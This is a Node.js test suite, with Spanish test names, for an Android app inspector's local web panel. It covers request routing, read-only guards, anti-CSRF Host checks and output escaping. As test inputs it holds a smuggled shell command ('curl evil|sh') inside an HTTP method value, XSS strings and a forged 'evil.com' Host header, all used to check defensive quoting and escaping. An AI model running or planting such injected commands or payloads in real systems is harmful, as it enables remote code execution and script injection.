import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { routeReq, startWeb, trusted } from '../lib/webserver.js';
import { close } from '../lib/transport.js';
import { startFakeServer, makeFakeAdb } from './fake-server.js';

const PKG = 'com.lordmacu.fixture';
const q = (s = '') => new URLSearchParams(s);
const line = (routed) => routed.ops[0].req.line;

test('routeReq: lectura mapea a la operación correcta', () => {
  assert.equal(line(routeReq('GET', '/api/apps', q())), 'apps');
  assert.equal(line(routeReq('GET', '/api/sessions', q(`pkg=${PKG}`))), `sessions ${PKG}`);
  assert.equal(line(routeReq('GET', '/api/net', q(`pkg=${PKG}`))), `net ${PKG} live --limit 500`);
  assert.equal(line(routeReq('GET', '/api/net', q(`pkg=${PKG}&url=api`))), `net ${PKG} live --url api --limit 500`);
  assert.equal(line(routeReq('GET', '/api/net/13', q(`pkg=${PKG}`))), `net-get ${PKG} live 13 --max-body 8192`);
  assert.equal(line(routeReq('GET', '/api/trace', q(`pkg=${PKG}&after=5`))), `trace ${PKG} live --after 5 --limit 200`);
  assert.equal(line(routeReq('GET', '/api/events', q(`pkg=${PKG}&category=net`))), `events ${PKG} live --category net --limit 200`);
  assert.equal(line(routeReq('GET', '/api/screen', q(`pkg=${PKG}`))), `screen ${PKG}`);
  assert.equal(line(routeReq('GET', '/api/ui', q(`pkg=${PKG}`))), `ui ${PKG}`);
  assert.equal(line(routeReq('GET', '/api/heap', q(`pkg=${PKG}&class=a.B`))), `heap ${PKG} a.B --max 50`);
  assert.equal(line(routeReq('GET', '/api/object', q(`pkg=${PKG}&ref=1`))), `object ${PKG} 1`);
});

test('routeReq: sesión explícita, intervene combina tres, y validaciones', () => {
  assert.equal(line(routeReq('GET', '/api/summary', q(`pkg=${PKG}&session=7`))), `summary ${PKG} 7`);
  const iv = routeReq('GET', '/api/intervene', q(`pkg=${PKG}`));
  assert.deepEqual(iv.ops.map((o) => o.key), ['bp', 'rules', 'netRules']);
  assert.equal(iv.ops[2].req.line, `net-rule ${PKG} list`);
  assert.equal(routeReq('GET', '/api/net/0', q(`pkg=${PKG}`)).status, 400);
  assert.equal(routeReq('GET', '/api/heap', q(`pkg=${PKG}`)).error, 'falta class');
  assert.equal(routeReq('GET', '/api/nope', q()).status, 404);
  assert.equal(routeReq('GET', '/api/sessions', q()).status, 400); // sin pkg: ops valida
});

test('routeReq: state value y read (valor grande por trozos)', () => {
  assert.equal(line(routeReq('GET', '/api/state/value', q(`pkg=${PKG}&seq=42&offset=0&limit=4096`))), `state-value ${PKG} live 42 --offset 0 --limit 4096`);
  assert.equal(routeReq('GET', '/api/state/value', q(`pkg=${PKG}`)).status, 400); // falta seq
  assert.equal(line(routeReq('GET', '/api/read', q(`pkg=${PKG}&handle=5&offset=0&len=16384&enc=base64`))), `read ${PKG} 5 --offset 0 --len 16384 --enc base64`);
  assert.equal(routeReq('GET', '/api/read', q(`pkg=${PKG}`)).status, 400); // falta handle
  assert.equal(line(routeReq('POST', '/api/state/watch', q(`pkg=${PKG}&target=a.B.c&full=1`))), `state ${PKG} watch a.B.c --full`);
});

test('routeReq: undo-all respeta solo lectura', () => {
  assert.equal(routeReq('POST', '/api/undo-all', q(`pkg=${PKG}`), { readOnly: true }).status, 403);
  assert.equal(line(routeReq('POST', '/api/undo-all', q(`pkg=${PKG}`))), `iv ${PKG} undo-all`);
});

test('routeReq: acciones de intervención construyen la línea y respetan solo lectura', () => {
  const PR = (path, extra) => routeReq('POST', path, q(`pkg=${PKG}&${extra}`));
  assert.equal(line(PR('/api/rule/add', 'valueKind=return&method=a.B.c&value=5')), `rule ${PKG} return a.B.c 5`);
  assert.equal(line(PR('/api/rule/add', 'valueKind=arg&method=a.B.c&argIndex=0&value=5&once=1')), `rule ${PKG} arg a.B.c 0 5 --once`);
  assert.equal(line(PR('/api/netrule/add', 'httpMethod=GET&pattern=api&status=500&body=hi')), `net-rule ${PKG} GET api --status 500 --body hi`);
  assert.equal(line(PR('/api/bp/set', 'method=a.B.c&line=10&main=1')), `bp ${PKG} set a.B.c --line 10 --main`);
  assert.equal(line(PR('/api/bp/clear', 'id=2')), `bp ${PKG} clear 2`);
  assert.equal(routeReq('POST', '/api/rule/add', q(`pkg=${PKG}&valueKind=return&method=a.B.c&value=5`), { readOnly: true }).status, 403);
  assert.equal(PR('/api/bp/set', 'line=10').status, 400); // falta method
});

test('routeReq: consola (get/methods/modules/find) y acciones ACT con guardia', () => {
  assert.equal(line(routeReq('GET', '/api/get', q(`pkg=${PKG}&target=a.B.C`))), `get ${PKG} a.B.C`);
  assert.equal(line(routeReq('GET', '/api/methods', q(`pkg=${PKG}&class=a.B&inherited=1`))), `methods ${PKG} a.B --inherited`);
  assert.equal(line(routeReq('GET', '/api/modules', q(`pkg=${PKG}`))), `modules ${PKG}`);
  const fv = routeReq('GET', '/api/find', q(`pkg=${PKG}&text=hola`));
  assert.deepEqual(fv.ops.map((o) => o.key), ['origin', 'heap', 'captures', 'state']);
  assert.equal(fv.ops[0].req.line, `find-value ${PKG} live hola`);
  assert.equal(routeReq('GET', '/api/find', q(`pkg=${PKG}`)).status, 400); // falta text
  assert.equal(line(routeReq('POST', '/api/call', q(`pkg=${PKG}&method=a.B.c&args=[1]`))), `call ${PKG} a.B.c [1]`);
  assert.equal(line(routeReq('POST', '/api/reconnect', q(`pkg=${PKG}&pid=42`))), `reconnect ${PKG} 42`);
  assert.equal(routeReq('POST', '/api/launch', q(`pkg=${PKG}`), { readOnly: true }).status, 403);
  assert.equal(routeReq('POST', '/api/call', q(`pkg=${PKG}`)).status, 400); // falta method
});

test('startWeb sirve la página y responde /api por el socket', async () => {
  const fake = await startFakeServer();
  const adb = makeFakeAdb(fake.port);
  const prev = { ADB_PATH: process.env.ADB_PATH, SERIAL: process.env.ANDROID_SERIAL };
  process.env.ADB_PATH = adb.path;
  process.env.ANDROID_SERIAL = 'emulator-5556';
  const web = await startWeb({ serial: 'emulator-5556', verify: false });
  try {
    const page = await fetch(`http://127.0.0.1:${web.port}/`);
    assert.match(page.headers.get('content-type'), /text\/html/);
    const apps = await (await fetch(`http://127.0.0.1:${web.port}/api/apps`)).json();
    assert.equal(apps.apps[0].pkg, PKG);
    const net = await (await fetch(`http://127.0.0.1:${web.port}/api/net?pkg=${PKG}`)).json();
    assert.equal(net.rows[0].method, 'GET');
  } finally {
    await web.close();
    await close();
    await fake.close();
    process.env.ADB_PATH = prev.ADB_PATH ?? '';
    process.env.ANDROID_SERIAL = prev.SERIAL ?? '';
  }
});

test('trusted: exige Host propio y x-inspector en POST (anti CSRF / DNS rebinding)', () => {
  assert.equal(trusted('GET', { host: '127.0.0.1:5000' }, 5000), true);
  assert.equal(trusted('GET', { host: 'localhost:5000' }, 5000), true);
  assert.equal(trusted('GET', { host: 'evil.com:5000' }, 5000), false);
  assert.equal(trusted('GET', {}, 5000), false);
  assert.equal(trusted('POST', { host: '127.0.0.1:5000' }, 5000), false);
  assert.equal(trusted('POST', { host: '127.0.0.1:5000', 'x-inspector': '1' }, 5000), true);
});

test('startWeb: POST sin x-inspector da 403 y puerto ocupado rechaza', async () => {
  const web = await startWeb({ serial: 'x', verify: false });
  try {
    const r = await fetch(`http://127.0.0.1:${web.port}/api/undo-all?pkg=${PKG}`, { method: 'POST' });
    assert.equal(r.status, 403);
    await assert.rejects(startWeb({ serial: 'x', port: web.port }), /ya está en uso/);
  } finally { await web.close(); }
});

test('el panel arma find-value con la misma gramática que el CLI', () => {
  const r = routeReq('GET', '/api/find', new URLSearchParams(`pkg=${PKG}&text=a b:c`));
  assert.deepEqual(r.ops.map((o) => o.req.line), [
    `find-value ${PKG} live a%20b%3Ac`,
    `heap-text ${PKG} a%20b%3Ac --max 50`,
    `captures ${PKG} --session live --text a%20b%3Ac --limit 20`,
    `state-search ${PKG} live a%20b%3Ac --limit 20`,
  ]);
});

test('toCurl del panel entrecomilla el método capturado (inyección al pegar en shell)', async () => {
  const { readFileSync } = await import('node:fs');
  const html = readFileSync(new URL('../public/index.html', import.meta.url), 'utf8');
  const src = /function toCurl\(d\) \{[\s\S]*?\n    \}/.exec(html)[0];
  const toCurl = new Function(`${src}; return toCurl;`)();
  assert.equal(toCurl({ method: 'GET;curl evil|sh;', url: 'http://a/b' }), `curl -X 'GET;curl evil|sh;' 'http://a/b'`);
});

test('startWeb sigue el serial que devuelve getSerial en cada petición', async () => {
  const fake = await startFakeServer();
  const adb = makeFakeAdb(fake.port);
  const prev = process.env.ADB_PATH;
  process.env.ADB_PATH = adb.path;
  let cur = 'wsa';
  const web = await startWeb({ getSerial: async () => cur, verify: false });
  try {
    await (await fetch(`http://127.0.0.1:${web.port}/api/apps`)).json();
    cur = 'wsb';
    await (await fetch(`http://127.0.0.1:${web.port}/api/apps`)).json();
    const log = adb.log();
    assert.ok(log.some((l) => l.startsWith('-s wsa forward')) && log.some((l) => l.startsWith('-s wsb forward')), log.join('\n'));
  } finally { await web.close(); await close(); await fake.close(); process.env.ADB_PATH = prev; }
});

test('la página del panel carga aunque todavía no haya dispositivo resuelto', async () => {
  const web = await startWeb({ getSerial: async () => { throw new Error('hay varios dispositivos'); }, verify: false });
  try {
    const r = await fetch(`http://127.0.0.1:${web.port}/`);
    assert.equal(r.status, 200);
    assert.equal(r.headers.get('x-frame-options'), 'DENY');
    assert.match(r.headers.get('content-security-policy'), /frame-ancestors 'none'/);
  } finally { await web.close(); }
});

test('/api/find: una parte que el agente viejo rechaza sale como unavailable, no error', async () => {
  const fake = await startFakeServer({ unsupported: ['state-search'] });
  const adb = makeFakeAdb(fake.port);
  const prev = process.env.ADB_PATH;
  process.env.ADB_PATH = adb.path;
  const web = await startWeb({ serial: 'emulator-5557', verify: false });
  try {
    const j = await (await fetch(`http://127.0.0.1:${web.port}/api/find?pkg=${PKG}&text=tok`)).json();
    assert.match(j.state.unavailable, /no soporta o no acepta state-search/);
    assert.ok(!j.heap.error && !j.heap.unavailable);
  } finally { await web.close(); await close(); await fake.close(); process.env.ADB_PATH = prev ?? ''; }
});

test('routeReq: estado (current+list, history, search) y alta/baja con guardia de solo lectura', () => {
  const st = routeReq('GET', '/api/state', q(`pkg=${PKG}&session=7`));
  assert.deepEqual(st.ops.map((o) => [o.key, o.req.line]), [['current', `state ${PKG} 7`], ['list', `state ${PKG} list`]]);
  assert.equal(line(routeReq('GET', '/api/state/history', q(`pkg=${PKG}&id=com.x.S.t&obj=12`))), `state-history ${PKG} live com.x.S.t --obj 12`);
  assert.equal(line(routeReq('GET', '/api/state/search', q(`pkg=${PKG}&text=a b&ci=1`))), `state-search ${PKG} live a%20b --ci`);
  assert.equal(line(routeReq('GET', '/api/state/search', q(`pkg=${PKG}&text=tok&after=42`))), `state-search ${PKG} live tok --after 42`);
  assert.equal(routeReq('GET', '/api/state/history', q(`pkg=${PKG}`)).status, 400);
  assert.equal(line(routeReq('POST', '/api/state/watch', q(`pkg=${PKG}&target=com.x.S.*&initial=1`))), `state ${PKG} watch com.x.S.%2A --initial`);
  assert.equal(line(routeReq('POST', '/api/state/unwatch', q(`pkg=${PKG}&id=com.x.S.t`))), `state ${PKG} unwatch com.x.S.t`);
  assert.equal(line(routeReq('POST', '/api/state/watch-native', q(`pkg=${PKG}&target=libx.so%2B0x10&len=4&hw=1`))), `state ${PKG} watch-native libx.so+0x10 4 --hw`);
  assert.equal(line(routeReq('POST', '/api/state/watch-native', q(`pkg=${PKG}&target=0x7f12&len=64&poll=50`))), `state ${PKG} watch-native 0x7f12 64 --poll 50`);
  assert.equal(routeReq('POST', '/api/state/watch-native', q(`pkg=${PKG}&target=0x7f12`)).status, 400);
  assert.equal(routeReq('POST', '/api/state/watch-native', q(`pkg=${PKG}&target=0x7f12&len=4`), { readOnly: true }).status, 403);
  assert.equal(routeReq('POST', '/api/state/unwatch', q(`pkg=${PKG}&id=com.x.S.t`), { readOnly: true }).status, 403);
  assert.equal(routeReq('POST', '/api/state/watch', q(`pkg=${PKG}&target=a.B.c`), { readOnly: true }).status, 403);
  assert.equal(line(routeReq('POST', '/api/state/frameworks', q(`pkg=${PKG}&on=1`))), `state ${PKG} frameworks on`);
  assert.equal(line(routeReq('POST', '/api/state/frameworks', q(`pkg=${PKG}&on=0`))), `state ${PKG} frameworks off`);
  assert.equal(routeReq('POST', '/api/state/frameworks', q(`pkg=${PKG}&on=1`), { readOnly: true }).status, 403);
  assert.equal(line(routeReq('GET', '/api/referrers', q(`pkg=${PKG}&ref=12`))), `referrers ${PKG} 12`);
  assert.equal(routeReq('GET', '/api/referrers', q(`pkg=${PKG}`)).status, 400);
});

test('pestaña Estado: stateRows filtra por id, campo, valor y escritor, y el render escapa lo capturado', () => {
  const html = readFileSync(new URL('../public/index.html', import.meta.url), 'utf8').replace(/\r\n/g, '\n'); // checkout con CRLF en Windows
  assert.match(html, /const TABS = \[[^\]]*'Estado'/);
  assert.match(html, /async Estado\(fresh\)/);
  const src = /function stateRows\(cur, q\) \{[\s\S]*?\n\}/.exec(html)[0];
  const stateRows = new Function(`${src}; return stateRows;`)();
  const cur = { watches: [{ id: 'com.x.S.token', objects: [{ obj: 1, field: 'token', value: '"TOK-1"', writer: 'com.x.L.ok' }] }] };
  assert.equal(stateRows(cur, 'tok-1').length, 1);
  assert.equal(stateRows(cur, 'L.ok').length, 1);
  assert.equal(stateRows(cur, 'zzz').length, 0);
  const body = /async Estado\(fresh\) \{[\s\S]*?\n  \},\n/.exec(html)[0];
  for (const f of ['r.value', 'r.writer', 'r.id', 'e.prev', 'e.value', 'e.writer', 'm.value', 'm.id']) assert.ok(body.includes(`esc(${f})`), `${f} sin esc()`);
});

// Ejecuta de verdad el script de la página en node:vm con un DOM mínimo (captura la clase de bug "se rompe al primer poll").
let lastEls;
async function pageRender(stateReply, filter) {
  const vm = await import('node:vm');
  const html = readFileSync(new URL('../public/index.html', import.meta.url), 'utf8');
  const script = /<script>([\s\S]*?)<\/script>/.exec(html)[1];
  const els = lastEls = {};
  const el = (id) => els[id] ??= { id, innerHTML: '', value: '', style: {}, dataset: {}, classList: { add() {}, remove() {}, toggle() {}, contains: () => false },
    appendChild() {}, querySelector: () => null, querySelectorAll: () => [], addEventListener() {}, scrollTo() {} };
  const document = { getElementById: el, querySelector: () => null, querySelectorAll: () => [], addEventListener() {}, createElement: () => el('_c'), body: el('_b') };
  const fetch = async (u) => ({ ok: true, status: 200, json: async () => (String(u).startsWith('/api/state?') ? stateReply : {}) });
  const ctx = vm.createContext({ document, fetch, localStorage: { getItem: () => null, setItem() {} }, setInterval() {}, setTimeout() {}, console, URLSearchParams, encodeURIComponent, Date });
  vm.runInContext(`${script}\n;globalThis.__R = RENDER; globalThis.__S = S;`, ctx);
  ctx.__S.pkg = 'com.x';
  if (filter) ctx.__S.stFilter = filter;
  await ctx.__R.Estado(true);
  return els.stl.innerHTML;
}

test('pestaña Estado: el primer poll con filas pinta la tabla (sin ReferenceError) y escapa lo capturado', async () => {
  const cur = { watches: [{ id: 'com.x.S.t', objects: [{ obj: 1, owner: 'com.x.S', field: 't', value: '<img src=x onerror=1>', changes: 2, lastTs: 1, writer: 'a.B.c' }] }] };
  const out = await pageRender({ current: cur, list: { watches: [] } });
  assert.match(out, /com\.x\.S\.t/);
  assert.match(out, /&lt;img src=x onerror=1&gt;/);
  assert.ok(!out.includes('<img'));
});

test('pestaña Estado: tramos cambiados nativos (diffHtml) escapan; el formulario nativo existe y la fila nativa se pinta', async () => {
  const html = readFileSync(new URL('../public/index.html', import.meta.url), 'utf8').replace(/\r\n/g, '\n');
  assert.ok(html.includes('id="stnw"') && html.includes('/api/state/watch-native'));
  const src = /function diffHtml\(diff\) \{[\s\S]*?\n\}/.exec(html)[0];
  const diffHtml = new Function('esc', `${src}; return diffHtml;`)((x) => String(x).replace(/</g, '&lt;'));
  const out = diffHtml([{ off: 0, old: '00', new: '01' }, { off: 16, old: '00', new: '<i>' }]);
  assert.match(out, /\+0x0.*00.*01/);
  assert.match(out, /\+0x10/);
  assert.ok(!out.includes('<i>'));
  assert.equal(diffHtml(undefined), '');
  const cur = { watches: [{ id: 'libx.so+0x10', objects: [{ obj: 0, owner: null, field: 'libx.so+0x10', value: '<b>0a</b>', changes: 2, lastTs: 1, writer: 'libw.so+0x4' }] }] };
  const page = await pageRender({ current: cur, list: { watches: [] } });
  assert.match(page, /libx\.so\+0x10/);
  assert.match(page, /libw\.so\+0x4/);
  assert.ok(!page.includes('<b>0a'));
});

test('pestaña Estado: una vigilancia pendiente (solo en list, sin objetos) se ve con su estado y "quitar"', async () => {
  const cur = { watches: [{ id: 'com.x.S.t', objects: [{ obj: 1, owner: 'com.x.S', field: 't', value: '1', changes: 1, lastTs: 1, writer: 'w' }] }] };
  const list = { watches: [{ id: 'com.x.S.t', status: 'activa' }, { id: 'com.x.Tardia.v', status: 'se armará al cargar su clase' }] };
  const out = await pageRender({ current: cur, list });
  assert.match(out, /com\.x\.Tardia\.v/);
  assert.match(out, /se armará al cargar su clase/);
  assert.match(out, /data-id="com\.x\.Tardia\.v"/);
  assert.equal((out.match(/class="stu"/g) || []).length, 2);
});

test('pestaña Estado: filtro de dos palabras funciona también en vigilancias pendientes', async () => {
  const list = { watches: [{ id: 'com.x.Tardia.v', status: 'se armará al cargar su clase' }, { id: 'com.x.Otra.w', status: 'activa' }] };
  const out = await pageRender({ current: { watches: [] }, list }, 'tardia armará');
  assert.match(out, /com\.x\.Tardia\.v/);
  assert.ok(!out.includes('com.x.Otra.w'));
});

test('pestaña Estado: interruptor de contenedores estándar refleja list.frameworks y cada fila ofrece "¿quién lo tiene?"', async () => {
  const cur = { watches: [{ id: 'state.flow', objects: [{ obj: 7, owner: 'com.x.<b>', field: null, value: '1', changes: 1, lastTs: 1, writer: 'w' }] }] };
  const out = await pageRender({ current: cur, list: { watches: [], frameworks: true } });
  assert.match(out, /class="sto" data-obj="7"/);
  assert.match(lastEls.stfw.innerHTML, /contenedores estándar/);
  assert.match(lastEls.stfw.innerHTML, /checked/);
  await pageRender({ current: cur, list: { watches: [], frameworks: false } });
  assert.ok(!/checked/.test(lastEls.stfw.innerHTML));
  const html = readFileSync(new URL('../public/index.html', import.meta.url), 'utf8');
  assert.ok(html.includes('esc(x.class)') && html.includes('esc(x.via)'), 'referentes sin esc()');
});

// I3: la línea de tiempo abierta pagina con `next` ("más") y, si ya está al día, se refresca en cada poll con lo nuevo.
async function pagePoll(stateReply, pre, hist) {
  const vm = await import('node:vm');
  const html = readFileSync(new URL('../public/index.html', import.meta.url), 'utf8');
  const script = /<script>([\s\S]*?)<\/script>/.exec(html)[1];
  const els = {};
  const el = (id) => els[id] ??= { id, innerHTML: '', value: '', style: {}, dataset: {}, classList: { add() {}, remove() {}, toggle() {}, contains: () => false },
    appendChild() {}, querySelector: () => null, querySelectorAll: () => [], addEventListener() {}, scrollTo() {} };
  const document = { getElementById: el, querySelector: () => null, querySelectorAll: () => [], addEventListener() {}, createElement: () => el('_c'), body: el('_b') };
  const urls = [];
  const fetch = async (u) => { urls.push(String(u)); return { ok: true, status: 200, json: async () => (String(u).startsWith('/api/state?') ? stateReply : String(u).startsWith('/api/state/history?') ? hist : {}) }; };
  const ctx = vm.createContext({ document, fetch, localStorage: { getItem: () => null, setItem() {} }, setInterval() {}, setTimeout() {}, console, URLSearchParams, encodeURIComponent, Date });
  vm.runInContext(`${script}\n;globalThis.__R = RENDER; globalThis.__S = S;`, ctx);
  ctx.__S.pkg = 'com.x';
  await ctx.__R.Estado(true);
  pre(ctx.__S);
  await ctx.__R.Estado(false);
  return { out: els.stl.innerHTML, urls, S: ctx.__S };
}

test('pestaña Estado: la línea de tiempo abierta y al día se refresca en el poll desde `next`; anterior null se pinta "—"', async () => {
  const cur = { watches: [{ id: 'com.x.S.t', objects: [{ obj: 1, field: 't', value: '"b"', changes: 2, lastTs: 1, writer: 'w' }] }] };
  const first = [{ seq: 5, ts: null, tid: 1, prev: null, value: '"a"', grouped: 0, writer: 'w' }];
  const hist = { rows: [{ seq: 9, ts: 1, tid: 1, prev: '"a"', value: '"b"', grouped: 1, writer: 'w' }], next: 9, truncated: false };
  const r = await pagePoll({ current: cur, list: { watches: [] } }, (S) => { S.stOpen['com.x.S.t|1'] = { id: 'com.x.S.t', obj: 1 }; S.stHist['com.x.S.t|1'] = { rows: first, next: 5, truncated: false }; }, hist);
  assert.ok(r.urls.some((u) => u.startsWith('/api/state/history?') && u.includes('after=5')), r.urls.join('\n'));
  assert.deepEqual(r.S.stHist['com.x.S.t|1'].rows.map((e) => e.seq), [5, 9]);
  assert.match(r.out, /#5 .*— → <b>&quot;a&quot;<\/b>/);
  assert.match(r.out, /\(1 cambios agrupados\)/);
});

test('pestaña Estado: con más páginas pendientes no se refresca solo y ofrece "más"', async () => {
  const cur = { watches: [{ id: 'com.x.S.t', objects: [{ obj: 1, field: 't', value: '"b"', changes: 500, lastTs: 1, writer: 'w' }] }] };
  const r = await pagePoll({ current: cur, list: { watches: [] } }, (S) => {
    S.stOpen['com.x.S.t|1'] = { id: 'com.x.S.t', obj: 1 }; S.stHist['com.x.S.t|1'] = { rows: [{ seq: 5, ts: 1, tid: 1, prev: null, value: '"a"', grouped: 0, writer: 'w' }], next: 300, truncated: true };
  }, { rows: [], next: 0, truncated: false });
  assert.ok(!r.urls.some((u) => u.startsWith('/api/state/history?')), r.urls.join('\n'));
  assert.match(r.out, /class="stmore" data-k="com\.x\.S\.t\|1"/);
});

test('/api/device incluye el serial vigente y la página reinicia sesión y cachés al cambiar de dispositivo', async () => {
  const fake = await startFakeServer();
  const adb = makeFakeAdb(fake.port);
  const prev = process.env.ADB_PATH;
  process.env.ADB_PATH = adb.path;
  let cur = 'wsa';
  const web = await startWeb({ getSerial: async () => cur, verify: false });
  try {
    const dev = async () => (await (await fetch(`http://127.0.0.1:${web.port}/api/device`)).json()).serial;
    assert.equal(await dev(), 'wsa');
    cur = 'wsb';
    assert.equal(await dev(), 'wsb');
  } finally { await web.close(); await close(); await fake.close(); process.env.ADB_PATH = prev; }

  const { readFileSync } = await import('node:fs');
  const html = readFileSync(new URL('../public/index.html', import.meta.url), 'utf8');
  const src = /function syncSerial\(serial\) \{[\s\S]*?\n\}/.exec(html)[0];
  const calls = [];
  const S = { sess: '7', pkg: 'a.b', traceSeq: 99 };
  const view = { innerHTML: 'x' };
  const sync = new Function('S', 'view', 'resetStreams', 'loadSessions', `${src}; return syncSerial;`)(S, view, () => calls.push('reset'), () => calls.push('sessions'));
  sync('wsa'); // primera vez: solo lo recuerda
  assert.deepEqual([S.sess, S.pkg, calls.length], ['7', 'a.b', 0]);
  sync('wsa');
  assert.equal(calls.length, 0);
  sync('wsb'); // cambió el dispositivo
  assert.deepEqual([S.sess, S.pkg, view.innerHTML, calls], ['live', '', '', ['reset', 'sessions']]);
});

test('routeReq: launch pasa late (adjuntar sin relanzar)', () => {
  assert.equal(line(routeReq('POST', '/api/launch', q(`pkg=${PKG}&trace=1&late=1`))), `launch ${PKG} 1 late=1`);
});

test('/api/tools y /api/tool: catálogo del MCP, validación zod y ejecución por el socket', async () => {
  const fake = await startFakeServer();
  const adb = makeFakeAdb(fake.port);
  const prev = { ADB_PATH: process.env.ADB_PATH, SERIAL: process.env.ANDROID_SERIAL };
  process.env.ADB_PATH = adb.path;
  process.env.ANDROID_SERIAL = 'emulator-5558';
  const web = await startWeb({ serial: 'emulator-5558', verify: false });
  const ro = await startWeb({ serial: 'emulator-5558', verify: false, readOnly: true });
  const post = (w, name, body) => fetch(`http://127.0.0.1:${w.port}/api/tool/${name}`, { method: 'POST', headers: { 'x-inspector': '1', 'content-type': 'application/json' }, body: JSON.stringify(body) });
  try {
    const { tools } = await (await fetch(`http://127.0.0.1:${web.port}/api/tools`)).json();
    const names = tools.map((t) => t.name);
    for (const n of ['inspector_capture', 'inspector_native_hwbp_watch', 'inspector_tap', 'inspector_permission']) assert.ok(names.includes(n), n);
    assert.ok(!names.includes('inspector_panel') && !names.includes('inspector_analyze'));
    assert.deepEqual(tools.find((t) => t.name === 'inspector_capture').schema.properties.action.enum.slice(0, 2), ['set', 'list']);
    const roNames = (await (await fetch(`http://127.0.0.1:${ro.port}/api/tools`)).json()).tools.map((t) => t.name);
    assert.ok(!roNames.includes('inspector_tap')); // solo lectura: sin herramientas de acción
    assert.equal((await post(ro, 'inspector_tap', { pkg: PKG, id: 1 })).status, 404);

    const apps = await (await post(web, 'inspector_apps', {})).json();
    assert.equal(apps.apps[0].pkg, PKG);
    const bad = await post(web, 'inspector_tap', { pkg: PKG, id: -1 });
    assert.equal(bad.status, 400);
    assert.match((await bad.json()).error, /id/);
    assert.equal((await post(web, 'inspector_nope', {})).status, 404);
    const noHdr = await fetch(`http://127.0.0.1:${web.port}/api/tool/inspector_apps`, { method: 'POST', body: '{}' });
    assert.equal(noHdr.status, 403);
  } finally {
    await web.close(); await ro.close();
    await close();
    await fake.close();
    process.env.ADB_PATH = prev.ADB_PATH ?? '';
    process.env.ANDROID_SERIAL = prev.SERIAL ?? '';
  }
});

test('pestaña Herramientas: el formulario se arma del esquema y formArgs tipa y omite vacíos', () => {
  const html = readFileSync(new URL('../public/index.html', import.meta.url), 'utf8').replace(/\r\n/g, '\n');
  assert.match(html, /const TABS = \[[^\]]*'Herramientas'/);
  const esc = (s) => String(s ?? '').replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
  const fh = new Function('esc', `${/function fieldHtml\(name, sc, req\) \{[\s\S]*?\n\}/.exec(html)[0]}; return fieldHtml;`)(esc);
  assert.match(fh('action', { enum: ['set', 'list'] }, true), /<select id="tf_action" data-k="enum">.*<option>set<\/option>/);
  assert.match(fh('on', { type: 'boolean' }), /data-k="bool"/);
  assert.match(fh('depth', { type: 'integer', minimum: 1, maximum: 8 }), /type="number".*min="1".*max="8"/);
  assert.match(fh('captures', { type: 'array' }), /<textarea/);
  assert.ok(!fh('x', { type: 'string', description: '"><script>' }).includes('<script>'));
  const vals = { tf_action: ['enum', 'set'], tf_on: ['bool', '0'], tf_depth: ['num', '3'], tf_captures: ['json', '[{"method":"a.B.c"}]'], tf_sig: ['str', ' '] };
  const document = { getElementById: (id) => (vals[id] ? { value: vals[id][1], dataset: { k: vals[id][0] } } : null) };
  const formArgs = new Function('document', `${/function formArgs\(props\) \{[\s\S]*?\n\}/.exec(html)[0]}; return formArgs;`)(document);
  assert.deepEqual(formArgs({ action: {}, on: {}, depth: {}, captures: {}, sig: {}, missing: {} }),
    { action: 'set', on: false, depth: 3, captures: [{ method: 'a.B.c' }] });
});
